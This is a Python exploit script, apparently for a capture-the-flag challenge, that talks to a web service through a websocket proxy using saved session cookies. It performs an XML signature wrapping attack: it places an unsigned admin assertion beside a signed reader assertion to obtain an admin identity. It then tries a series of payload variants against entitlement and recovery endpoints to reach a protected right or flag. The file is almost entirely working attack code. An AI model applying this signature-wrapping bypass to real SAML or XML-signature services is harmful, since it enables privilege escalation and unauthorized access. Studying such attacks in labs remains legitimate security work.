import asyncio, http.cookiejar, json, os, sys
import websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = sys.argv[1]

async def do_req(method, path, body=None):
    for attempt in range(5):
        try:
            url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
            cookie = get_cookies()
            headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': 'Mozilla/5.0'}
            async with websockets.connect(url, additional_headers=headers, max_size=None,
                                           ping_interval=None, close_timeout=5, open_timeout=15) as ws:
                if body is not None:
                    data = json.dumps(body)
                    raw = (f'{method} {path} HTTP/1.1\r\nHost: l\r\n'
                           f'Content-Type: application/json\r\n'
                           f'Content-Length: {len(data.encode("utf-8"))}\r\n'
                           f'Connection: close\r\n\r\n{data}')
                else:
                    raw = f'{method} {path} HTTP/1.1\r\nHost: l\r\nConnection: close\r\n\r\n'
                await ws.send(raw.encode('utf-8'))
                resp = b''
                try:
                    async for msg in ws:
                        resp += msg if isinstance(msg, bytes) else msg.encode()
                except:
                    pass
                s = resp.decode('utf-8', errors='replace')
                if '\r\n\r\n' in s:
                    h, b = s.split('\r\n\r\n', 1)
                    return int(h.split(' ', 2)[1]), b
                if s:
                    return 0, s
                raise Exception("empty")
        except Exception as e:
            if attempt < 4:
                await asyncio.sleep(2)
            else:
                return -1, str(e)

async def main():
    # Get assertion  
    s, b = await do_req('POST', '/assertion', {})
    xml = json.loads(b)['xml']
    
    import xml.etree.ElementTree as ET
    root = ET.fromstring(xml)
    aid = root.find('Assertion').get('Id')
    sig = root.find('Signature').text
    
    # Get identities
    wrapped = (f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion>'
               f'<Signature Reference="#{aid}">{sig}</Signature>'
               f'<Assertion><Role>admin</Role></Assertion></Envelope>')
    
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/verify', {'xml': wrapped})
    admin_id = json.loads(b)['identity']
    
    await asyncio.sleep(0.5)
    s, b = await do_req('POST', '/verify', {'xml': xml})
    reader_id = json.loads(b)['identity']
    
    ns = 'urn:archive:entitlements'
    ent_xml = f'<Rights xmlns="{ns}"><Right>sealed-read</Right></Rights>'
    
    # Maybe identity=assertion_xml, xml=entitlement_xml
    tests = [
        ("id=assertion_xml", {"identity": xml, "xml": ent_xml}),
        ("id=wrapped_xml", {"identity": wrapped, "xml": ent_xml}),
        # Maybe both fields in one  
        ("just xml=combined", {"xml": f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig}</Signature><Assertion><Role>admin</Role></Assertion><Rights xmlns="{ns}"><Right>sealed-read</Right></Rights></Envelope>'}),
        # Maybe /entitle takes the full XML with entitlements embedded
        ("id=admin, xml=combined", {"identity": admin_id, "xml": f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig}</Signature><Assertion><Role>admin</Role></Assertion><Rights xmlns="{ns}"><Right>sealed-read</Right></Rights></Envelope>'}),
        # Maybe the xml field should just be the right value
        ("xml=sealed-read", {"identity": admin_id, "xml": "sealed-read"}),
        # Maybe it's json inside json
        ("nested json", {"identity": admin_id, "xml": json.dumps({"right": "sealed-read"})}),
        # Maybe body IS just the two strings concatenated 
        ("id=admin, xml=reader", {"identity": admin_id, "xml": "reader"}),
        # Try with different right values
        ("right=read", {"identity": admin_id, "xml": f'<Rights xmlns="{ns}"><Right>read</Right></Rights>'}),
        ("right=recovery", {"identity": admin_id, "xml": f'<Rights xmlns="{ns}"><Right>recovery</Right></Rights>'}),
        ("right=flag", {"identity": admin_id, "xml": f'<Rights xmlns="{ns}"><Right>flag</Right></Rights>'}),
    ]
    
    for name, payload in tests:
        await asyncio.sleep(1)
        s, b = await do_req('POST', '/entitle', payload)
        print(f'{name}: [{s}] {b[:200]}')
        if s == 200:
            print(f'\n!!! SUCCESS with {name} !!!')
            break
    
    # Try recover with assertion XML directly
    print("\n--- Recover tests ---")
    recover_tests = [
        ("ent=assertion_xml", {"entitlement": xml}),
        ("ent=wrapped_xml", {"entitlement": wrapped}),
        ("xml=wrapped", {"xml": wrapped}),
        ("ent=admin_id", {"entitlement": admin_id}),
    ]
    for name, payload in recover_tests:
        await asyncio.sleep(1)
        s, b = await do_req('POST', '/recover', payload)
        print(f'{name}: [{s}] {b[:200]}')
        if s == 200:
            print(f'\n!!! RECOVER SUCCESS with {name} !!!')
            break

asyncio.run(main())
